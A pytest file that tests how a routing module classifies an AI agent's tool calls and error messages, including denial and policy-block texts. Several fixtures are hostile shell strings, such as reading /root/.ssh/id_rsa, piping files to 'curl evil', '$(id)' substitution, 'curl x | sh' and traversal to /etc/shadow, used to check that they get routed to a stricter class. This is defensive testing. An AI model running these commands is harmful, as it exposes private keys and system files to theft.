import pytest
from routes import route_of, src_class, input_key, service_of, err_class

MP_FIND = "/var/lib/multipass/bin/mp.py find --state x gmail"


@pytest.mark.parametrize("tool,inp,route", [
    ("mcp__My_VPS__run_command", {"command": MP_FIND}, "R0"),
    ("mcp__My_VPS__run_command", {"command": "cat /var/lib/multipass/config.json"}, "R0"),
    ("mcp__My_VPS__read_file", {"path": "/var/lib/multipass/registry/stops.jsonl"}, "R0"),
    ("mcp__My_VPS__read_file", {"path": "/etc/hosts"}, "R4"),
    ("mcp__My_VPS__run_command", {"command": "gh api repos/x"}, "R4"),
    ("mcp__My_VPS__write_file", {"path": "/var/lib/x", "content": "y"}, "R4"),
    ("mcp__My_VPS__otto_list_tasks", {}, "R0"),
    ("mcp__My_VPS__otto_task_status", {}, "R0"),
    ("mcp__My_VPS__otto_prepare_task", {}, "R10"),
    ("mcp__My_VPS__phone_prepare_call", {}, "R10"),
    ("mcp__My_VPS__imessage_search", {}, "R0"),
    ("mcp__My_VPS__imessage_get_conversation", {}, "R0"),
    ("mcp__My_VPS__weave_search", {}, "R2"),
    ("mcp__My_VPS__drive_search", {}, "R2"),
    ("mcp__My_VPS__chrome_history", {}, "R2"),
    ("mcp__My_VPS__keep_search", {}, "R1"),
    ("mcp__memory__memory_read", {}, "R0"),
    ("mcp__claude-code-remote__search_sessions", {}, "R0"),
    ("mcp__claude-code-remote__list_events", {}, "R0"),
    ("mcp__claude-code-remote__send_later", {}, "R12"),
    ("mcp__Gmail__search_threads", {}, "R0"),
    ("mcp__Gmail__get_message", {}, "R0"),
    ("mcp__Gmail__send_message", {}, "R1"),
    ("mcp__Google_Calendar__list_events", {}, "R0"),
    ("mcp__Google_Calendar__create_event", {}, "R1"),
    ("mcp__Google_Drive__search_files", {}, "R2"),
    ("mcp__Granola__get_meetings", {}, "R2"),
    ("mcp__Pocket__search_pocket_conversations", {}, "R2"),
    ("mcp__Limitless__searchLifelogsWithTranscripts", {}, "R2"),
    ("mcp__Plaid_MCP__plaid_transactions", {}, "R2"),
    ("WebSearch", {"query": "x"}, "R3"),
    ("WebFetch", {"url": "https://example.com"}, "R3"),
    ("mcp__TinyFish__search", {}, "R3"),
    ("mcp__TinyFish__fetch_content", {}, "R3"),
    ("mcp__remote-browser__browser_navigate", {}, "R7"),
    ("mcp__remote-browser__browser_snapshot", {}, "R3r"),
    ("mcp__remote-browser__browser_take_screenshot", {}, "R3r"),
    ("mcp__claude-in-chrome__navigate", {}, "R8"),
    ("mcp__hearthbot__connect_chrome", {}, "R8"),
    ("ToolSearch", {"query": "select:x"}, "R1"),
    ("mcp__Unknown__thing", {}, "R1"),
    ("SearchSkills", {}, "R6"),
    ("SearchMcpRegistry", {}, "R6"),
    ("mcp__Context7__query-docs", {}, "R6"),
    ("mcp__Hugging_Face__hub_repo_search", {}, "R6"),
    ("Skill", {}, "R6"),
    ("Bash", {"command": "ls -la"}, "R5"),
    ("NotebookEdit", {}, "R5"),
    ("mcp__Bland__create_call", {}, "R10"),
    ("mcp__Bland__get_call_log", {}, "R1"),
    ("CronCreate", {}, "R12"),
    ("mcp__claude-code-remote__create_trigger", {}, "R12"),
    ("mcp__computer-use__computer_use_click", {}, "R9"),
])
def test_route_of(tool, inp, route):
    assert route_of(tool, inp) == route


@pytest.mark.parametrize("tool,inp", [
    ("Bash", {"command": "python3 /home/user/multipass/scripts/mp.py --state /tmp/s gap"}),
    ("mcp__hearthbot__reply", {"text": "hi"}),
    ("mcp__hearthbot__update_status", {"text": "x"}),
    ("mcp__hearthbot__this_task", {}),
    ("mcp__hearthbot__no_reply_needed", {}),
    ("Agent", {"prompt": "x"}),
])
def test_route_none(tool, inp):
    assert route_of(tool, inp) is None


@pytest.mark.parametrize("tool,inp,src", [
    ("mcp__My_VPS__run_command", {"command": MP_FIND}, "recipes"),
    ("mcp__My_VPS__read_file", {"path": "/var/lib/multipass/x"}, "server-state"),
    ("mcp__My_VPS__otto_list_requests", {}, "agents"),
    ("mcp__My_VPS__imessage_search", {}, "messages"),
    ("mcp__memory__memory_list", {}, "memory"),
    ("mcp__claude-code-remote__list_sessions", {}, "sessions"),
    ("mcp__hearthbot__fetch_thread", {}, "channels"),
    ("mcp__hearthbot__list_projects", {}, "channels"),
    ("mcp__Gmail__get_thread", {}, "mail"),
    ("mcp__Google_Calendar__search_events", {}, "calendar"),
    ("WebSearch", {"query": "x"}, None),
    ("mcp__Gmail__send_message", {}, None),
    ("Bash", {"command": "ls"}, None),
])
def test_src_class(tool, inp, src):
    assert src_class(tool, inp) == src


def test_mp_find_is_recipes_not_vps_state_and_other_run_is_r4():
    assert route_of("mcp__My_VPS__run_command", {"command": MP_FIND}) == "R0"
    assert src_class("mcp__My_VPS__run_command", {"command": MP_FIND}) == "recipes"
    assert route_of("mcp__My_VPS__run_command", {"command": "ls /tmp"}) == "R4"


def test_input_key_variation_trap():
    base = {"url": "https://www.Example.com/path/?b=2&a=1", "q": "hello  world"}
    variants = [
        {"url": "https://example.com/path?a=1&b=2", "q": "hello world"},
        {"q": "  hello\tworld ", "url": "https://EXAMPLE.com/path/?a=1&b=2"},
        {"q": "hello world", "url": "https://www.example.com/path?b=2&a=1"},
    ]
    k = input_key("WebFetch", base)
    for v in variants:
        assert input_key("WebFetch", v) == k


def test_input_key_distinguishes_real_differences():
    a = input_key("WebFetch", {"url": "https://example.com/a"})
    assert a != input_key("WebFetch", {"url": "https://example.com/b"})
    assert a != input_key("WebFetch", {"url": "https://example.com/a?x=1"})
    assert a != input_key("mcp__remote-browser__browser_navigate", {"url": "https://example.com/a"})


def test_input_key_is_sha1_hex_and_handles_none():
    k = input_key("Bash", None)
    assert len(k) == 40 and all(c in "0123456789abcdef" for c in k)


@pytest.mark.parametrize("tool,inp,svc", [
    ("WebFetch", {"url": "https://www.example.org/x?y=1"}, "example.org"),
    ("mcp__claude-in-chrome__navigate", {"url": "https://Shop.Example.com/cart"}, "shop.example.com"),
    ("mcp__Gmail__search_threads", {"query": "x"}, "Gmail"),
    ("mcp__My_VPS__run_command", {"command": "ls"}, "My_VPS"),
    ("WebSearch", {"query": "x"}, "WebSearch"),
    ("Bash", {"command": "ls"}, "Bash"),
])
def test_service_of(tool, inp, svc):
    assert service_of(tool, inp) == svc


@pytest.mark.parametrize("payload,cls", [
    ({"hook_event_name": "PermissionDenied"}, "denied"),
    ({"hook_event_name": "PostToolUseFailure", "error": "HTTP 429 Too Many Requests"}, "transient"),
    ({"error": "503 Service Unavailable"}, "transient"),
    ({"error": "request timed out after 30s"}, "transient"),
    ({"error": "read ECONNRESET"}, "transient"),
    ({"error": "getaddrinfo ENOTFOUND api.example.com"}, "transient"),
    ({"error": "Please try again temporarily"}, "transient"),
    ({"error": "Permission denied by policy"}, "denied"),
    ({"error": "Action blocked by policy"}, "denied"),
    ({"error": "Request was denied by the auto-mode classifier"}, "denied"),
    ({"error": "tool not allowed for this session"}, "denied"),
    ({"error": "No such file or directory"}, "hard"),
    ({"error": "invalid argument: url"}, "hard"),
    ({"error": ""}, "unknown"),
    ({"error": None}, "unknown"),
    ({}, "unknown"),
    ({"hook_event_name": "PostToolUseFailure"}, "unknown"),
])
def test_err_class(payload, cls):
    assert err_class(payload) == cls


# --- review round 1 fixes -------------------------------------------------------------------

@pytest.mark.parametrize("text,cls", [
    # Denials must win over transient-looking numbers (SAID-NO is never retryable).
    ("Permission denied by classifier: blocked 503 bytes", "denied"),
    ("Command denied by auto mode; cannot write 512 chars", "denied"),
    ("Blocked by policy: action temporarily not allowed", "denied"),
    ("Permission to use Gmail has been denied", "denied"),
    ("The user doesn't want to proceed with this tool use", "denied"),
    ("The user declined this tool use", "denied"),
    ("User declined the permission prompt", "denied"),
    # Bare numbers in prose are not HTTP statuses.
    ("File not found: line 500", "hard"),
    ("Wrote the file: 512 chars", "hard"),
    ("Read 429 rows and stopped", "hard"),
    ("error: line 503 is malformed", "hard"),
    # HTTP-shaped status codes stay transient.
    ("API Error: 503", "transient"),
    ("HTTP/1.1 502 Bad Gateway", "transient"),
    ("status 500 from upstream", "transient"),
    ("HTTP 429 Too Many Requests", "transient"),
    ("502 Bad Gateway", "transient"),
    ("upstream returned 5xx", "transient"),
])
def test_err_class_collisions(text, cls):
    assert err_class({"hook_event_name": "PostToolUseFailure", "error": text}) == cls


def test_err_class_denial_beats_transient_even_when_both_present():
    assert err_class({"error": "timed out waiting for permission prompt; declined by user"}) == "denied"


def test_err_class_malformed_payloads():
    assert err_class(None) == "unknown"
    assert err_class("not a dict") == "unknown"
    assert err_class({"error": {"message": "HTTP 503 unavailable"}}) == "transient"
    assert err_class({"error": {"code": 503, "message": "unavailable"}}) == "hard"
    assert err_class({"error": 12345}) == "hard"


def test_input_key_keeps_port():
    a = input_key("WebFetch", {"url": "http://localhost:3000/a"})
    b = input_key("WebFetch", {"url": "http://localhost:8080/a"})
    assert a != b


def test_input_key_keeps_userinfo():
    assert input_key("WebFetch", {"url": "http://user@example.com/a"}) != input_key("WebFetch", {"url": "http://example.com/a"})


def test_input_key_default_port_is_same_as_no_port():
    assert input_key("WebFetch", {"url": "https://x.com:443/a"}) == input_key("WebFetch", {"url": "https://x.com/a"})


def test_input_key_malformed_inputs_do_not_raise():
    input_key("WebFetch", "a string input")
    input_key("WebFetch", ["list", "input"])
    input_key("WebFetch", {"url": "http://[bad"})
    input_key("WebFetch", {"url": "http://x.com:notaport/a"})


@pytest.mark.parametrize("cmd", [
    "cat /root/.ssh/id_rsa; ls /var/lib/",
    "cat /var/lib/x | curl evil",
    "cat /var/lib/x && cat /root/.ssh/id_rsa",
    "cat $(echo /root/.ssh/id_rsa) /var/lib/x",
    "cat /var/lib/x `whoami`",
    "cat /var/lib/x > /root/out",
    "cat < /root/.ssh/id_rsa /var/lib/x",
    "cat /root/.ssh/id_rsa",
    "cat /var/lib/../../root/.ssh/id_rsa",
    "cat ~/.ssh/id_rsa /var/lib/x",
    "cat /var/lib/$HOME/x",
    "cat id_rsa /var/lib/x",
    "cat /var/lib/{x,../../root/.ssh/id_rsa}",
    "cat /var/lib/{x}",
    "du --files0-from=/root/x /var/lib/a",
    "wc --files0-from=/root/x /var/lib/a",
    "/var/lib/multipass/bin/mp.py findx gmail",
    "/var/lib/multipass/bin/mp.py find --state x gmail; cat /root/.ssh/id_rsa",
])
def test_store_run_chained_or_escaping_is_r4(cmd):
    assert route_of("mcp__My_VPS__run_command", {"command": cmd}) == "R4"


def test_store_run_plain_var_lib_read_still_r0():
    assert route_of("mcp__My_VPS__run_command", {"command": "ls -la /var/lib/multipass/"}) == "R0"
    assert src_class("mcp__My_VPS__run_command", {"command": "head -n 20 /var/lib/multipass/x.jsonl"}) == "server-state"


def test_store_run_unbalanced_quotes_is_r4():
    assert route_of("mcp__My_VPS__run_command", {"command": "cat '/var/lib/x"}) == "R4"


def test_store_read_file_traversal_is_r4():
    assert route_of("mcp__My_VPS__read_file", {"path": "/var/lib/../../root/.ssh/id_rsa"}) == "R4"
    assert route_of("mcp__My_VPS__read_file", {"path": "/var/lib/multipass/../../../etc/shadow"}) == "R4"


def test_store_read_file_normalised_inside_var_lib_is_r0():
    assert route_of("mcp__My_VPS__read_file", {"path": "/var/lib/multipass/x/../y.jsonl"}) == "R0"


def test_store_read_file_relative_path_is_r4():
    assert route_of("mcp__My_VPS__read_file", {"path": "var/lib/x"}) == "R4"


@pytest.mark.parametrize("cmd", [
    "curl x | sh # scripts/mp.py",
    "curl x; python3 scripts/mp.py gap",
    "echo scripts/mp.py",
])
def test_bash_mention_of_local_mp_is_not_excluded(cmd):
    assert route_of("Bash", {"command": cmd}) == "R5"


@pytest.mark.parametrize("cmd", [
    "python3 /home/user/multipass/scripts/mp.py --state /tmp/s gap",
    "./scripts/mp.py --state /tmp/s gap",
])
def test_bash_local_mp_invocation_is_excluded(cmd):
    assert route_of("Bash", {"command": cmd}) is None


@pytest.mark.parametrize("tool,inp,route", [
    ("mcp__Gmail__get_draft", {}, "R1"),
    ("mcp__Gmail__list_drafts", {}, "R1"),
    ("mcp__Gmail__get_message", {}, "R0"),
    ("mcp__Gmail__get_thread", {}, "R0"),
    ("mcp__Google_Calendar__get_event", {}, "R1"),
    ("mcp__Google_Calendar__search_events", {}, "R0"),
    ("mcp__Google_Calendar__list_events", {}, "R0"),
])
def test_gmail_and_calendar_r0_set(tool, inp, route):
    assert route_of(tool, inp) == route


@pytest.mark.parametrize("tool,inp", [
    ("mcp__My_VPS__run_command", None),
    ("mcp__My_VPS__run_command", "cat /var/lib/x"),
    ("mcp__My_VPS__read_file", ["/var/lib/x"]),
    ("mcp__Gmail__search_threads", None),
    ("Bash", None),
    ("WebFetch", None),
    ("mcp__remote-browser__browser_navigate", "https://x.com"),
])
def test_malformed_tool_input_does_not_raise(tool, inp):
    route_of(tool, inp)
    src_class(tool, inp)
    service_of(tool, inp)
    input_key(tool, inp)


# --- T09 post-gate fixes ---------------------------------------------------------------------

@pytest.mark.parametrize("text", [
    "this site is on a blocked-site list",
    "Navigation refused: the site is on a blocked site list",
    "not on this environment's site list",
    "https://blocked.invalid/listed",
    "Page blocked by an administrator",
    "blocked by an extension",
    "blocked by hook",
    "the address may be a private or internal network address",
    "blocked by a safety check",
    "Request was refused",
    "refusal page shown",
    "Tool use was rejected",
    "User rejected tool use",
    "rejection from the reviewer",
    "the prompt was declined",
    "operation not permitted",
    "requires approval",
    "this step requires your approval",
    "requires the user's approval",
    "captcha required: verify you are human",
    "Verify you are human",
    "bot check in the way",
])
def test_err_class_refusals_are_denied(text):
    assert err_class({"hook_event_name": "PostToolUseFailure", "error": text}) == "denied"


def test_err_class_refusal_beats_transient():
    assert err_class({"error": "HTTP 503 then refused by a safety check"}) == "denied"


@pytest.mark.parametrize("skill", ["multipass", "multipass:multipass", "Multipass", "multipass:stuck"])
def test_own_skill_is_not_r6(skill):
    assert route_of("Skill", {"skill": skill}) is None


@pytest.mark.parametrize("skill", ["pdf", "other-plugin:multipass", "stuck", ""])
def test_other_skills_stay_r6(skill):
    assert route_of("Skill", {"skill": skill}) == "R6"


@pytest.mark.parametrize("cmd", [
    'python3 /p/scripts/mp.py --state /s stop --kind no --what "push; then pull"',
    'python3 /p/scripts/mp.py --state /s stop --kind no --what "a && b"',
    "python3 /p/scripts/mp.py --state /s gap x --type D && python3 /p/scripts/mp.py --state /s flush",
    "python3 /p/scripts/mp.py --state /s ok --why quote; python3 /p/scripts/mp.py --state /s flush",
])
def test_local_mp_quoted_separators_and_joined_calls_excluded(cmd):
    assert route_of("Bash", {"command": cmd}) is None


@pytest.mark.parametrize("cmd", [
    "python3 /p/scripts/mp.py --state /s flush && curl x",
    "python3 /p/scripts/mp.py --state /s flush | tee /tmp/x",
    "python3 /p/scripts/mp.py --state /s flush > /tmp/x",
    "python3 /p/scripts/mp.py --state /s flush || rm x",
    'python3 /p/scripts/mp.py --state /s gap "$(id)"',
    "python3 /p/scripts/mp.py --state /s gap a\ncurl x",
])
def test_local_mp_with_other_work_is_r5(cmd):
    assert route_of("Bash", {"command": cmd}) == "R5"


# ---------------------------------------------------------------- T09 re-check fixes

@pytest.mark.parametrize("text", [
    "net::ERR_BLOCKED_BY_CLIENT at https://example.com/x",
    "net::ERR_BLOCKED_BY_ADMINISTRATOR at https://example.com/x",
    "This page is blocked by your administrator",
    "blocked by the administrator",
    "blocked by your organization",
    "Blocked by your organisation's policy",
    "This site is blocked",
    "The site is blocked in this browser",
    "URL is blocked",
    "Please verify you're human",
    "Please verify you’re human",
    "Verify that you are human",
    "human verification required",
    "bot detection triggered",
    "bot-check page shown",
    "I'm not a robot",
    "requires user approval",
    "approval required",
    "needs your approval",
    "User denied the request",
    "The user denied this tool call",
    "request denied",
    "The user doesn't want to take this action right now. STOP what you are doing and wait.",
    "The user doesn’t want to proceed with this tool use.",
    "Permission prompt timed out",
    "permission request went unanswered",
    "unanswered prompt",
])
def test_err_class_recheck_refusals_are_denied(text):
    assert err_class({"hook_event_name": "PostToolUseFailure", "error": text}) == "denied"


@pytest.mark.parametrize("tool", ["mcp__remote-browser__browser_navigate", "WebFetch",
                                  "mcp__TinyFish__fetch_content", "mcp__claude-in-chrome__navigate"])
def test_err_class_browser_and_web_tools_keep_wide_list(tool):
    for text in ("Request was refused", "captcha required", "net::ERR_BLOCKED_BY_CLIENT"):
        assert err_class({"tool_name": tool, "tool_input": {"url": "https://x.com"}, "error": text}) == "denied"


def test_err_class_permission_prompt_timeout_beats_transient():
    assert err_class({"error": "Permission prompt timed out after 60s"}) == "denied"
    assert err_class({"tool_name": "Bash", "tool_input": {"command": "ls"},
                      "error": "Permission prompt timed out"}) == "denied"


@pytest.mark.parametrize("text", [
    "ModuleNotFoundError: No module named 'x'",
    "Traceback (most recent call last):\nModuleNotFoundError: No module named 'requests'",
])
def test_err_class_module_not_found_is_hard_not_transient(text):
    assert err_class({"error": text}) == "hard"


@pytest.mark.parametrize("text", ["getaddrinfo ENOTFOUND api.example.com", "Error: ENOTFOUND",
                                  "getaddrinfo EAI_AGAIN host"])
def test_err_class_enotfound_token_stays_transient(text):
    assert err_class({"error": text}) == "transient"


BASH = {"command": "python3 -m pytest -q"}


@pytest.mark.parametrize("text,cls", [
    ("Exit code 1\nFAILED tests/test_x.py::test_a - AssertionError: Request was refused", "hard"),
    ("Exit code 1\nE   assert 'User rejected tool use' == 'denied'", "hard"),
    ("Exit code 1\n1 failed: the prompt was declined; operation not permitted", "hard"),
    ("Exit code 1\ncaptcha required: verify you are human (fixture)", "hard"),
    ("Exit code 1\nauto mode classifier fixture text", "hard"),
    ("Exit code 1\nE  'The user doesn't want to take this action' != 'x'", "hard"),
    ("Exit code 1\nassert 'this site is on a blocked-site list'", "hard"),
    ("Exit code 1\nsite list mismatch", "hard"),
    ("Exit code 1\nrequest timed out", "transient"),
    ("1 failed, 3 passed: Request was refused", "hard"),
    ("FAILED: requires approval; rejection from the reviewer; declined", "hard"),
])
def test_err_class_program_output_is_not_a_no(text, cls):
    assert err_class({"tool_name": "Bash", "tool_input": BASH, "error": text}) == cls


@pytest.mark.parametrize("text,cls", [
    ("Exit code 7\ncurl: (7) Failed to connect to localhost port 8080 after 0 ms: Connection refused", "hard"),
    ("curl: (7) Failed to connect to localhost port 8080: Connection refused", "hard"),
    ("Exit code 1\n ! [rejected]        main -> main (fetch first)\nerror: failed to push some refs", "hard"),
    ("Exit code 1\n ! [remote rejected] main -> main (pre-receive hook declined)", "hard"),
    ("Exit code 126\nbash: ./run.sh: Permission denied", "hard"),
    ("Exit code 1\nOperation not permitted", "hard"),
])
def test_err_class_shell_failures_are_hard(text, cls):
    assert err_class({"tool_name": "Bash", "tool_input": {"command": "curl localhost:8080"},
                      "error": text}) == cls


@pytest.mark.parametrize("tool,ti", [
    ("Bash", {"command": "curl https://x.com"}),
    ("NotebookEdit", {"notebook_path": "/a.ipynb"}),
    ("mcp__My_VPS__run_command", {"command": "systemctl restart x"}),
])
@pytest.mark.parametrize("text", [
    "Permission to use Bash with command curl https://x.com has been denied.",
    "Permission for this tool use was denied",
    "The user doesn't want to take this action right now. STOP what you are doing and wait for the user to tell you how to proceed.",
    "The user doesn't want to proceed with this tool use. The tool use was rejected.",
    "Denied by the auto mode classifier",
    "This action was blocked by auto mode",
    "Hook PreToolUse:Bash denied this tool",
    "blocked by PreToolUse hook: no",
    "Permission prompt timed out",
    "host is not on this environment's site list",
    "this site is on a blocked-site list",
    "agent proxy: no rule or network setting allows this host",
])
def test_err_class_harness_denial_still_denied_for_output_tools(tool, ti, text):
    assert err_class({"tool_name": tool, "tool_input": ti, "error": text}) == "denied"
